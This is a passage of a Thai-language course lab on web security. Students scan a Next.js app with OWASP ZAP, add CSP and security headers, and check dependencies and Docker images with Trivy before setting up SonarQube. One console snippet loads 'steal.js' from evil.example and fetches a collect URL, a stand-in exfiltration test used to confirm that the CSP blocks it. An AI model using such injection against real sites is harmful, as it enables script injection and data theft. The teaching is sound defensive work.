                        <p><strong>4.5 ฝึก Debug:</strong> (ก) เปิด DevTools แท็บ <strong>Sources</strong> กด Ctrl+P พิมพ์ <code class="inline-code">useStudents</code> คลิกเลขบรรทัด <code class="inline-code">dispatch({ type: "load_success" ...</code> เพื่อวาง Breakpoint แล้วกดปุ่ม "โหลดข้อมูลใหม่" เบราว์เซอร์จะหยุดให้ดูค่า <code class="inline-code">data</code> (Production Build ก็ดูได้เพราะ DevTools แสดงโค้ดที่บีบอัดแล้ว ถ้าอ่านยากให้ทำในโหมดพัฒนา) (ข) ดู Log ฝั่งเซิร์ฟเวอร์ของ Score API ด้วย <code class="inline-code">docker compose logs -f api</code> ในโฟลเดอร์ score-api แล้วกดโหลดข้อมูลใหม่ จะเห็นคำขอที่ Next.js ส่งไป</p>
                    </div>
                </div>

                <div class="step-box">
                    <div class="step-num">ขั้นตอนที่ 5</div>
                    <div class="step-detail">
                        <strong>ติดตั้ง OWASP ZAP และสแกนเว็บครั้งแรก (Baseline Scan)</strong>
                        <p><strong>5.1</strong> ดาวน์โหลด Image ของ ZAP (ประมาณ 3.5 GB ทำล่วงหน้าได้) แล้วสร้างโฟลเดอร์เก็บรายงานในโปรเจกต์ โดยให้เซิร์ฟเวอร์ Production จากขั้นตอนที่ 4 ยังทำงานอยู่:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">PowerShell (หน้าต่างใหม่ ที่โฟลเดอร์ first-nextjs-app)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>docker pull ghcr.io/zaproxy/zaproxy:stable
mkdir zap
docker run --rm -v "${PWD}\zap:/zap/wrk:rw" -t ghcr.io/zaproxy/zaproxy:stable zap-baseline.py -t http://host.docker.internal:3000 -r before.html -I</pre>
</div>
                        <p>ใช้เวลาประมาณ 2 นาที (Spider 1 นาที แล้ว Passive Scan) ผลจริง:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">Output (ตัดรายการ URL และกฎที่ PASS ออก)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>PS&gt; docker run --rm -v "${PWD}\zap:/zap/wrk:rw" -t ghcr.io/zaproxy/zaproxy:stable zap-baseline.py -t http://host.docker.internal:3000 -r before.html -I
Using the Automation Framework
Total of 30 URLs
WARN-NEW: Missing Anti-clickjacking Header [10020] x 5 
WARN-NEW: X-Content-Type-Options Header Missing [10021] x 4 
WARN-NEW: User Controllable HTML Element Attribute (Potential XSS) [10031] x 4 
WARN-NEW: Server Leaks Information via "X-Powered-By" HTTP Response Header Field(s) [10037] x 5 
WARN-NEW: Content Security Policy (CSP) Header Not Set [10038] x 5 
WARN-NEW: Non-Storable Content [10049] x 10 
WARN-NEW: Permissions Policy Header Not Set [10063] x 5 
WARN-NEW: Authentication Request Identified [10111] x 1 
WARN-NEW: Absence of Anti-CSRF Tokens [10202] x 2 
WARN-NEW: Cross-Origin-Embedder-Policy Header Missing or Invalid [90004] x 13 
FAIL-NEW: 0	FAIL-INPROG: 0	WARN-NEW: 10	WARN-INPROG: 0	INFO: 0	IGNORE: 0	PASS: 58</pre>
</div>
                        <p><strong>5.2</strong> เปิดไฟล์ <code class="inline-code">zap\before.html</code> ได้รายงานแบบรูปที่ 8.5 คลิกชื่อแต่ละรายการเพื่ออ่านคำอธิบาย URL ที่พบ และวิธีแก้ แล้วจัดกลุ่มการตัดสินใจ:</p>
                        <table class="grading-table" style="margin: 10px 0;">
                            <tr><th width="40%">รายการ (รหัสกฎ)</th><th width="18%">การตัดสินใจ</th><th>เหตุผล</th></tr>
                            <tr><td>CSP Not Set (10038), Anti-clickjacking (10020), X-Content-Type-Options (10021), X-Powered-By (10037), Permissions Policy (10063), COOP/CORP (90004)</td><td>แก้</td><td>แก้ได้ด้วย Header ใน next.config.mjs (ขั้นตอนที่ 6)</td></tr>
                            <tr><td>Absence of Anti-CSRF Tokens (10202)</td><td>False Positive</td><td>Server Actions ตรวจ Origin เอง และ Cookie เป็น SameSite=Lax</td></tr>
                            <tr><td>User Controllable HTML Element Attribute (10031)</td><td>False Positive</td><td>ค่า <code>$ACTION_...</code> คือรหัสของ Server Action ที่ React สร้าง ไม่ได้มาจากผู้ใช้</td></tr>
                            <tr><td>Non-Storable Content, Authentication Request Identified (10049, 10111)</td><td>ข้อมูลประกอบ</td><td>ระดับ Informational ไม่ใช่ช่องโหว่</td></tr>
                            <tr><td>Cross-Origin-Embedder-Policy (90004)</td><td>ยอมรับ</td><td>ระบบไม่ได้ใช้ความสามารถที่ต้องมี COEP และเปิดแล้วอาจทำให้โหลดทรัพยากรบางอย่างไม่ได้</td></tr>
                        </table>
                    </div>
                </div>

                <div class="step-box">
                    <div class="step-num">ขั้นตอนที่ 6</div>
                    <div class="step-detail">
                        <strong>เพิ่ม Security Headers และ CSP แล้วสแกนซ้ำ ทั้งเว็บและ Score API</strong>
                        <p><strong>6.1</strong> แก้ <code class="inline-code">next.config.mjs</code> (เก็บค่าเดิม cacheComponents, partialPrefetching, allowedDevOrigins ไว้):</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">next.config.mjs</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>const isDev = process.env.NODE_ENV === "development";

// Content Security Policy: บอกเบราว์เซอร์ว่าโหลดอะไรจากที่ไหนได้บ้าง (แบบไม่ใช้ Nonce จึงยังใช้ Partial Prerendering ได้)
// โหมดพัฒนาต้องมี 'unsafe-eval' เพราะ React ใช้ eval แสดง Error ฝั่งเซิร์ฟเวอร์ในเบราว์เซอร์
const csp = [
  "default-src 'self'",
  `script-src 'self' 'unsafe-inline'${isDev ? " 'unsafe-eval'" : ""}`,
  "style-src 'self' 'unsafe-inline'",
  "img-src 'self' blob: data:",
  "font-src 'self'",
  "connect-src 'self'",
  "object-src 'none'",
  "base-uri 'self'",
  "form-action 'self'",
  "frame-ancestors 'none'",
].join("; ");

const securityHeaders = [
  { key: "Content-Security-Policy", value: csp },
  { key: "X-Content-Type-Options", value: "nosniff" }, // ห้ามเดาชนิดไฟล์ (MIME sniffing)
  { key: "X-Frame-Options", value: "DENY" }, // ห้ามเว็บอื่นฝังหน้าเราใน iframe (Clickjacking) สำหรับเบราว์เซอร์รุ่นเก่า
  { key: "Referrer-Policy", value: "strict-origin-when-cross-origin" },
  { key: "Permissions-Policy", value: "camera=(), microphone=(), geolocation=()" },
  { key: "Cross-Origin-Opener-Policy", value: "same-origin" }, // แยกหน้าต่างของเราจากหน้าที่เปิดด้วย window.open
  { key: "Cross-Origin-Resource-Policy", value: "same-origin" }, // ไฟล์ของเราห้ามเว็บอื่นนำไปฝัง
];

/** @type {import('next').NextConfig} */
const nextConfig = {
  cacheComponents: true,
  partialPrefetching: true,
  allowedDevOrigins: ["192.168.1.45"],
  poweredByHeader: false, // ไม่ส่ง X-Powered-By: Next.js บอกผู้โจมตีว่าใช้เทคโนโลยีอะไร
  async headers() {
    return [{ source: "/(.*)", headers: securityHeaders }];
  },
};

export default nextConfig;</pre>
</div>
                        <p><strong>6.2</strong> Build และ Start ใหม่ตามข้อ 4.1 แล้วตรวจ Header ด้วย curl:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">PowerShell</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>curl.exe -I http://localhost:3000/students</pre>
</div>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">Output</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>HTTP/1.1 200 OK
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' blob: data:; font-src 'self'; connect-src 'self'; object-src 'none'; base-uri 'self'; form-action 'self'; frame-ancestors 'none'
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=(), microphone=(), geolocation=()
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin
Vary: rsc, next-router-state-tree, next-router-prefetch, next-router-segment-prefetch, Accept-Encoding
link: &lt;/_next/static/media/293c566c2e1d69ac-s.p.0h0-3wqrkgcb1.woff2&gt;; rel=preload; as="font"; crossorigin=""; type="font/woff2", &lt;/_next/static/media/ce92d22f98cba196-s.p.3ok2djvs6w93k.woff2&gt;; rel=preload; as="font"; crossorigin=""; type="font/woff2"
x-nextjs-stale-time: 300
x-nextjs-prerender: 1
x-nextjs-postponed: 1
Cache-Control: private, no-cache, no-store, max-age=0, must-revalidate
Content-Type: text/html; charset=utf-8
Date: Fri, 11 Dec 2026 07:45:13 GMT
Connection: keep-alive
Keep-Alive: timeout=5</pre>
</div>
                        <p>ทดสอบว่าเว็บยังทำงานครบ: เปิดหน้าต่างๆ, Login ด้วย <code class="inline-code">teacher</code> / <code class="inline-code">password123</code>, เพิ่มและลบนักศึกษา แล้วดู Console ว่าไม่มีข้อความ <code class="inline-code">violates the following Content Security Policy</code> จากนั้นวางโค้ดนี้ใน Console เพื่อทดสอบว่า CSP บล็อกสคริปต์จากภายนอกจริง (ได้ผลตามกล่อง Output ในเรื่องที่ 8.6):</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">JavaScript (วางใน Console ของ DevTools)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>const s = document.createElement("script");
s.src = "https://evil.example/steal.js";
document.head.append(s);
fetch("https://evil.example/collect?c=1").catch((e) =&gt; console.log("fetch:", e.message));</pre>
</div>
                        <p><strong>6.3</strong> สร้างโฟลเดอร์ <code class="inline-code">.zap</code> และไฟล์ <code class="inline-code">rules.tsv</code> ตามที่แสดงในเรื่องที่ 8.7 (คั่นแต่ละช่องด้วยปุ่ม Tab ไม่ใช่ช่องว่าง) คัดลอกไปไว้ในโฟลเดอร์ zap แล้วสแกนซ้ำโดยไม่ใส่ <code class="inline-code">-I</code>:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">PowerShell</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>copy .zap\rules.tsv zap\
docker run --rm -v "${PWD}\zap:/zap/wrk:rw" -t ghcr.io/zaproxy/zaproxy:stable zap-baseline.py -t http://host.docker.internal:3000 -c rules.tsv -r after.html</pre>
</div>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">Output</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>PS&gt; docker run --rm -v "${PWD}\zap:/zap/wrk:rw" -t ghcr.io/zaproxy/zaproxy:stable zap-baseline.py -t http://host.docker.internal:3000 -c rules.tsv -r after.html
Using the Automation Framework
Total of 30 URLs
IGNORE: User Controllable HTML Element Attribute (Potential XSS) [10031] x 4 
IGNORE: Non-Storable Content [10049] x 10 
IGNORE: Authentication Request Identified [10111] x 1 
IGNORE: Absence of Anti-CSRF Tokens [10202] x 2 
WARN-NEW: CSP: script-src unsafe-inline [10055] x 10 
WARN-NEW: Cross-Origin-Embedder-Policy Header Missing or Invalid [90004] x 5 
FAIL-NEW: 0	FAIL-INPROG: 0	WARN-NEW: 2	WARN-INPROG: 0	INFO: 0	IGNORE: 4	PASS: 62
PS&gt; $LASTEXITCODE
2</pre>
</div>
                        <div class="image-container">
                            <div>
                                <figure class="custom-image-box" style="max-width: 700px;">
                                    <img src="img/unit8-zap-after.png" alt="ภาพหน้าจอรายงาน ZAP หลังแก้ไข สรุป High 0, Medium 3, Low 1, Informational 5 รายการที่เหลือคือ Absence of Anti-CSRF Tokens, CSP script-src unsafe-inline, CSP style-src unsafe-inline, Cross-Origin-Embedder-Policy และรายการ Informational" class="responsive-img">
                                    <figcaption class="image-caption">
                                        <strong>รูปที่ 8.8:</strong> รายงาน HTML หลังแก้ไข: รายการเรื่อง Header หายไป เหลือ unsafe-inline ของ CSP ที่ยอมรับไว้ และรายการที่ rules.tsv กำหนดเป็น IGNORE (รายงาน HTML ยังแสดงทุกรายการ ส่วน rules.tsv มีผลกับผลสรุปและ Exit Code)
                                        <span class="image-source">🔗 แหล่งอ้างอิงภาพ: ภาพหน้าจอจากการรันโค้ดตัวอย่างจริง</span>
                                    </figcaption>
                                </figure>
                            </div>
                        </div>
                        <p><strong>6.4 Score API (Back-End):</strong> สแกน API ด้วยคำสั่งเดียวกันโดยเปลี่ยนเป้าหมายเป็น <code class="inline-code">-t http://host.docker.internal:4000/api/students</code> ผลจริงก่อนแก้มี WARN 3 รายการ: X-Content-Type-Options Header Missing (10021), Server Leaks Information via "X-Powered-By" (10037) และ Storable and Cacheable Content (10049) เพราะ Express ส่ง <code class="inline-code">X-Powered-By: Express</code> แก้ <code class="inline-code">src/server.js</code> ของ score-api บน Branch ใหม่ <code class="inline-code">feature/security-headers</code>:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">score-api/src/server.js (diff)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>@@ -6,2 +6,9 @@ const studentRoutes = require("./routes/students");
 const app = express();
+app.disable("x-powered-by"); // ไม่บอกผู้โจมตีว่าใช้ Express (ZAP กฎ 10037)
+
+// Header ความปลอดภัยพื้นฐานของ API ที่ตอบเป็น JSON (ZAP กฎ 10021)
+app.use((req, res, next) =&gt; {
+  res.set("X-Content-Type-Options", "nosniff");
+  next();
+});
 </pre>
</div>
                        <p>nodemon โหลดใหม่ให้อัตโนมัติ ตรวจด้วย <code class="inline-code">curl.exe -I http://localhost:4000/api/students</code> จะไม่มี X-Powered-By และมี <code class="inline-code">X-Content-Type-Options: nosniff</code> สแกนซ้ำเหลือ WARN 1 รายการ (10049 ระดับ Informational) สำหรับ API ขนาดใหญ่ทีมมักใช้ Middleware สำเร็จรูปอย่าง helmet ซึ่งตั้ง Header เหล่านี้ให้ครบในบรรทัดเดียว</p>
                    </div>
                </div>

                <div class="step-box">
                    <div class="step-num">ขั้นตอนที่ 7</div>
                    <div class="step-detail">
                        <strong>ติดตั้ง Trivy และสแกน Dependency, Secret และ Docker Image</strong>
                        <p><strong>7.1</strong> สแกนโปรเจกต์ Next.js (ข้าม node_modules และ .next เพราะ Trivy อ่าน package-lock.json อยู่แล้ว) Volume <code class="inline-code">trivy-cache</code> เก็บฐานข้อมูลช่องโหว่ไว้ ครั้งต่อไปจึงไม่ต้องดาวน์โหลดใหม่:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">Output</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>PS&gt; docker run --rm -v trivy-cache:/root/.cache/ -v "${PWD}:/src:ro" aquasec/trivy fs --scanners vuln,secret,misconfig --skip-dirs /src/node_modules --skip-dirs /src/.next /src
Report Summary

┌───────────────────┬──────┬─────────────────┬─────────┬───────────────────┐
│      Target       │ Type │ Vulnerabilities │ Secrets │ Misconfigurations │
├───────────────────┼──────┼─────────────────┼─────────┼───────────────────┤
│ package-lock.json │ npm  │        0        │    -    │         -         │
└───────────────────┴──────┴─────────────────┴─────────┴───────────────────┘
Legend:
- '-': Not scanned
- '0': Clean (no security findings detected)</pre>
</div>
                        <p>ผลคือ 0 ทั้งโปรเจกต์ Next.js และ score-api (สแกนด้วยคำสั่งเดียวกันที่โฟลเดอร์ score-api) เพราะทุกแพ็กเกจเป็นรุ่นล่าสุด</p>
                        <p><strong>7.2 ทดลองติดตั้งไลบรารีรุ่นเก่า:</strong> ที่โฟลเดอร์ score-api สั่งให้ npm แก้เฉพาะ lockfile เป็น jsonwebtoken 8.5.1 (ไม่ติดตั้งจริง) แล้วสแกน:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">PowerShell (โฟลเดอร์ score-api)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>docker compose exec api npm install --package-lock-only jsonwebtoken@8.5.1
docker run --rm -v trivy-cache:/root/.cache/ -v "${PWD}:/src:ro" aquasec/trivy fs --scanners vuln --skip-dirs /src/node_modules /src</pre>
</div>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">Output</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>PS&gt; docker run --rm -v trivy-cache:/root/.cache/ -v "${PWD}:/src:ro" aquasec/trivy fs --scanners vuln /src
package-lock.json (npm)
=======================
Total: 3 (UNKNOWN: 0, LOW: 0, MEDIUM: 2, HIGH: 1, CRITICAL: 0)

┌──────────────┬────────────────┬──────────┬────────┬───────────────────┬───────────────┬──────────────────────────────────────────────────────────┐
│   Library    │ Vulnerability  │ Severity │ Status │ Installed Version │ Fixed Version │                          Title                           │
├──────────────┼────────────────┼──────────┼────────┼───────────────────┼───────────────┼──────────────────────────────────────────────────────────┤
│ jsonwebtoken │ CVE-2022-23539 │ HIGH     │ fixed  │ 8.5.1             │ 9.0.0         │ jsonwebtoken: Unrestricted key type could lead to legacy │
│              │                │          │        │                   │               │ keys usagen                                              │
│              │                │          │        │                   │               │ https://avd.aquasec.com/nvd/cve-2022-23539               │
│              ├────────────────┼──────────┤        │                   │               ├──────────────────────────────────────────────────────────┤
│              │ CVE-2022-23540 │ MEDIUM   │        │                   │               │ jsonwebtoken: Insecure default algorithm in jwt.verify() │
│              │                │          │        │                   │               │ could lead to signature validation bypass...             │
│              │                │          │        │                   │               │ https://avd.aquasec.com/nvd/cve-2022-23540               │
│              ├────────────────┤          │        │                   │               ├──────────────────────────────────────────────────────────┤
│              │ CVE-2022-23541 │          │        │                   │               │ jsonwebtoken: Insecure implementation of key retrieval   │
│              │                │          │        │                   │               │ function could lead to Forgeable Public/Private...       │
│              │                │          │        │                   │               │ https://avd.aquasec.com/nvd/cve-2022-23541               │
└──────────────┴────────────────┴──────────┴────────┴───────────────────┴───────────────┴──────────────────────────────────────────────────────────┘</pre>
</div>
                        <p>เพิ่ม <code class="inline-code">--severity HIGH,CRITICAL --exit-code 1</code> แล้วดู <code class="inline-code">$LASTEXITCODE</code> จะได้ <code class="inline-code">1</code> (ถ้าเป็น CI จะหยุดทันที) ส่วน score-api ปัจจุบันได้ <code class="inline-code">0</code> จากนั้น <strong>คืนค่าเดิม</strong> ด้วย <code class="inline-code">git restore package.json package-lock.json</code></p>
                        <p><strong>7.3 สแกน Docker Image:</strong> ต้อง Mount Docker Socket เพื่อให้ Trivy อ่าน Image บนเครื่องได้ ใช้ <code class="inline-code">--pkg-types os</code> ดูเฉพาะแพ็กเกจของระบบปฏิบัติการ และ <code class="inline-code">--ignore-unfixed</code> ดูเฉพาะรายการที่แก้ได้:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">Output</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>PS&gt; docker run --rm -v trivy-cache:/root/.cache/ -v //var/run/docker.sock:/var/run/docker.sock aquasec/trivy image --pkg-types os --severity HIGH,CRITICAL --ignore-unfixed node:22-alpine
node:22-alpine (alpine 3.24.2)
==============================
Total: 10 (HIGH: 10, CRITICAL: 0)

┌───────────────┬─────────────────┬──────────┬────────┬───────────────────┬───────────────┬──────────────────────────────────────────────────────────────┐
│    Library    │  Vulnerability  │ Severity │ Status │ Installed Version │ Fixed Version │                            Title                             │
├───────────────┼─────────────────┼──────────┼────────┼───────────────────┼───────────────┼──────────────────────────────────────────────────────────────┤
│ busybox       │ CVE-2026-140044 │ HIGH     │ fixed  │ 1.37.0-r31        │ 1.37.0-r32    │ busybox: BusyBox: Information disclosure via unconfigured    │
│               │                 │          │        │                   │               │ HTTP daemon document root                                    │
│               │                 │          │        │                   │               │ https://avd.aquasec.com/nvd/cve-2026-140044                  │
├───────────────┤                 │          │        │                   │               │                                                              │
│ busybox-binsh │                 │          │        │                   │               │                                                              │
│               │                 │          │        │                   │               │                                                              │
│               │                 │          │        │                   │               │                                                              │
├───────────────┼─────────────────┤          │        ├───────────────────┼───────────────┼──────────────────────────────────────────────────────────────┤
│ libcrypto3    │ CVE-2026-107494 │          │        │ 3.5.8-r0          │ 3.5.10-r0     │ openssl: OpenSSL: Denial of Service via unbounded QUIC frame │
│               │                 │          │        │                   │               │ queueing                                                     │
│               │                 │          │        │                   │               │ https://avd.aquasec.com/nvd/cve-2026-107494                  │
... (ตัดบางส่วน: รวม 10 รายการใน busybox, openssl, musl และ zlib)

PS&gt; docker image inspect node:22-alpine --format '{{.Created}}'
2026-09-23T21:09:27.761584925Z
PS&gt; docker pull node:22-alpine
PS&gt; docker image inspect node:22-alpine --format '{{.Created}}'
2026-12-09T17:25:20.722100487Z
PS&gt; docker run ... aquasec/trivy image --pkg-types os --severity HIGH,CRITICAL --ignore-unfixed node:22-alpine
Report Summary

┌────────────────────────────────┬────────┬─────────────────┬─────────┐
│             Target             │  Type  │ Vulnerabilities │ Secrets │
├────────────────────────────────┼────────┼─────────────────┼─────────┤
│ node:22-alpine (alpine 3.25.0) │ alpine │        0        │    -    │
└────────────────────────────────┴────────┴─────────────────┴─────────┘
Legend:
- '-': Not scanned</pre>
</div>
                        <p>Image ที่ดาวน์โหลดไว้ตั้งแต่ต้นภาคเรียนมีช่องโหว่ 10 รายการ เพียง <code class="inline-code">docker pull</code> ก็ได้ Image ที่แก้แล้ว (Alpine 3.24.2 → 3.25.0) สั่ง <code class="inline-code">docker compose up -d --force-recreate</code> ในโปรเจกต์ทั้งสองเพื่อให้คอนเทนเนอร์ใช้ Image ใหม่ ทดลองสแกน <code class="inline-code">postgres:18</code> แล้วอภิปรายผลในกลุ่มตามเรื่องที่ 8.8</p>
                    </div>
                </div>

                <div class="step-box">
                    <div class="step-num">ขั้นตอนที่ 8</div>
                    <div class="step-detail">
                        <strong>ติดตั้ง SonarQube Community Edition วิเคราะห์โค้ด และผ่าน Quality Gate</strong>
                        <p><strong>8.1</strong> เปิดเซิร์ฟเวอร์ SonarQube (ใช้หน่วยความจำประมาณ 2 GB) แล้วรอจนมีข้อความ <code class="inline-code">SonarQube is operational</code> (1–2 นาที กด Ctrl+C เพื่อเลิกดู Log):</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">PowerShell</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>docker run -d --name sonarqube -p 9000:9000 -v sonarqube_data:/opt/sonarqube/data sonarqube:community
docker logs -f sonarqube</pre>
</div>
                        <p><strong>8.2</strong> เปิด <code class="inline-code">http://localhost:9000</code> Login ด้วย <code class="inline-code">admin</code> / <code class="inline-code">admin</code> ระบบบังคับให้ตั้งรหัสผ่านใหม่ทันที จากนั้น <strong>Create Project → Local project</strong> ตั้ง Display name และ Project key เป็น <code class="inline-code">first-nextjs-app</code>, Main branch name เป็น <code class="inline-code">main</code> → Next → <strong>Use the global setting</strong> → Create project → เลือกวิธีวิเคราะห์ <strong>Locally</strong> → Generate Token (ชนิด Project Analysis Token) แล้วคัดลอก Token ที่ขึ้นต้นด้วย <code class="inline-code">sqp_</code> เก็บไว้ในตัวแปรของ PowerShell (Token เทียบเท่ารหัสผ่าน ห้ามเขียนลงไฟล์ในโปรเจกต์หรือ commit):</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">PowerShell</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>$env:SONAR_TOKEN = "sqp_...วาง Token ที่คัดลอกมา..."</pre>
</div>
                        <p><strong>8.3</strong> สร้าง <code class="inline-code">sonar-project.properties</code> ที่โฟลเดอร์หลักของโปรเจกต์ และเพิ่มบรรทัด <code class="inline-code">.scannerwork/</code> ใน .gitignore:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">sonar-project.properties</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre># ตั้งค่าการวิเคราะห์ของ SonarQube (หน่วยที่ 8)
sonar.projectKey=first-nextjs-app
sonar.projectName=first-nextjs-app

# โค้ดที่ต้องตรวจ และโค้ดเทสต์ (แยกกันเพื่อไม่ให้นับเทสต์เป็นโค้ดของระบบ)
sonar.sources=app,lib,hooks,proxy.ts
sonar.tests=tests
sonar.exclusions=**/*.css
sonar.sourceEncoding=UTF-8

# ผล Coverage จาก npm run coverage (vitest --coverage)
